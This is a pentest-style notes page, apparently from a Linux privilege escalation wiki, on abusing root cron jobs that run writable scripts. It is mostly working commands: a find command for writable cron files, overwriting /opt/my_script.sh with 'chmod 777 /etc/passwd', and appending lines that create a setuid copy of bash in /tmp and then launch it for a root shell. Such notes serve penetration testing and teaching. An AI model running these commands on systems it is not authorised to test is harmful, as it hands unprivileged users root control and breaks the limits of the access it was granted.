#  Cron (File Overwrite) - Writable Script Exploitation

Writable Script Exploitation occurs when a cron job runs a script as root, but the script file itself has write permissions granted to a non-privileged user (like the user "armour"). This allows the user to modify the script to execute arbitrary commands as root, such as a reverse shell or privilege escalation commands.

## Steps to Exploit Writable Cron Jobs

### Find writable cron job scripts

- Locate cron job files or scripts that are writable by the current user.

- This command helps identify files related to scheduled tasks (`cron`) that the user can modify.

```bash
find /etc/cron* /var/spool/cron* -type f -writable 2>/dev/null
```

### Identify cron jobs running as root

- In cron configuration files like `/etc/crontab`, look for jobs that run scripts as root.

```bash
cat /etc/crontab
```

```bash
SHELL=/bin/bash
PATH=/sbin:/bin:/usr/sbin:/usr/bin:/home/armour

# For details see man 4 crontabs

# Example of job definition:
# .---------------- minute (0 - 59)
# |  .------------- hour (0 - 23)
# |  |  .---------- day of month (1 - 31)
# |  |  |  .------- month (1 - 12) OR jan,feb,mar,apr ...
# |  |  |  |  .---- day of week (0 - 6) (Sunday=0 or 7) OR sun,mon,tue,wed,thu,fri,sat
# |  |  |  |  |
# *  *  *  *  * user-name  command to be executed
  *  *  *  *  * root backup.sh
  *  *  *  *  * root run.sh
  *  *  *  *  * root /opt/my_script.sh
  *  *  *  *  * root /opt/my_backup.sh
  0  0  1  1  * root /opt/new_year.sh
  *  *  *  *  * root /usr/bin/bash /script/*.sh
  *  *  *  *  * root /usr/bin/tar czf /backup/armour/`date "+\%F-\%H-\%M"`.tar.gz /home/armour/*
```

- If `/opt/my_script.sh` is writable by the user, it becomes a vulnerability.

### Modify the writable script

- Replace or append commands in the script. For instance, to escalate privileges or execute a reverse shell:

- This changes the passwd file permissions as root at the next cron run.

```bash
echo 'chmod 777 /etc/passwd' > /opt/my_script.sh
```

```bash
chmod +x /opt/my_script.sh
```

### Example with fully writable script

- If a script like `/opt/my_script.sh` is writable:

```text
-rwxrwxrwx 1 root root 22 Feb 15 00:41 /opt/my_script.sh
```

- You can append malicious commands such as copying a setuid shell to escalate privileges:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' >> /opt/my_script.sh
```

- Later, running, gives a root shell.

```bash
/tmp/bash -p
```

## Related
- [Cron (Path)](Cron-(Path).md) — sibling cron PATH-hijack technique
- [Cron (Wildcards)](Cron-(Wildcards).md) — sibling cron wildcard injection
- [Cron logs](Cron-logs.md) — locate cron jobs in logs
- [pspy unprivileged Linux process snooping](../pspy-unprivileged-Linux-process-snooping.md) — spot cron jobs without root
- [Systemd and Systemd Timers](Systemd-and-Systemd-Timers.md) — alternative scheduled-task escalation
- [Linux Privilege Escalation](../README.md) — parent privesc overview
